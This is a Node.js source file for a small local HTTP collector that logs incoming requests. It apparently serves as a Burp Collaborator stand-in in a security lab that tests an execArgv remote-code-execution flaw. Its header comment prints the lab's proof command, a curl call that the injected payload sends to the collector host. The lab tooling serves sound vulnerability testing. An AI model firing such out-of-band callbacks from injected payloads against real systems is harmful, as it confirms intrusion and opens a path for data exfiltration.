'use strict';

/*
 * ============================================================================
 *  Tiny out-of-band interaction collector - a local Burp Collaborator
 *  stand-in. Plain http module, no Express (deliberately dependency-free so
 *  the collector keeps working no matter what happens to the lab process).
 *
 *  Behaviour:
 *    - ANY method + path (other than the two management endpoints below) is
 *      recorded into an in-memory list as { time, method, path, body }.
 *    - GET /logs  -> the recorded hits as a JSON array
 *    - GET /reset -> clears the list
 *
 *  In the lab the execArgv payload proves RCE by curling this collector:
 *      curl -d execargv-rce-confirmed http://collector:8888/execargv
 *  ("collector" is the compose service DNS name; from the host you read the
 *  hits at http://localhost:4702/logs).
 * ============================================================================
 */

const http = require('http');

const PORT = process.env.COLLECTOR_PORT || 8888;

/** @type {Array<{time: string, method: string, path: string, body: string}>} */
const hits = [];

function sendJson(res, status, payload) {
    const body = JSON.stringify(payload);
    res.writeHead(status, {
        'Content-Type': 'application/json; charset=utf-8',
        'Content-Length': Buffer.byteLength(body)
    });
    res.end(body);
}

function recordHit(req, done) {
    let body = '';
    req.setEncoding('utf8');
    req.on('data', (chunk) => { body += chunk; });
    req.on('end', () => {
        const hit = {
            time: new Date().toISOString(),
            method: req.method,
            path: req.url,
            body: body
        };
        hits.push(hit);
        console.log(`[collector] ${hit.method} ${hit.path} body=${JSON.stringify(hit.body)}`);
        done();
    });
}

const server = http.createServer((req, res) => {
    const pathname = (req.url || '/').split('?')[0];

    if (req.method === 'GET' && pathname === '/logs') {
        return sendJson(res, 200, hits);
    }

    if (req.method === 'GET' && pathname === '/reset') {
        hits.length = 0;
        return sendJson(res, 200, { status: 'ok', message: 'collector log cleared' });
    }

    // Everything else: record the interaction (this is the "Collaborator
    // received an HTTP interaction" moment).
    recordHit(req, () => sendJson(res, 200, { status: 'ok', message: 'interaction recorded' }));
});

server.listen(PORT, () => {
    console.log(`[collector] listening on http://0.0.0.0:${PORT}`);
    console.log('[collector] GET /logs to read hits, GET /reset to clear');
});
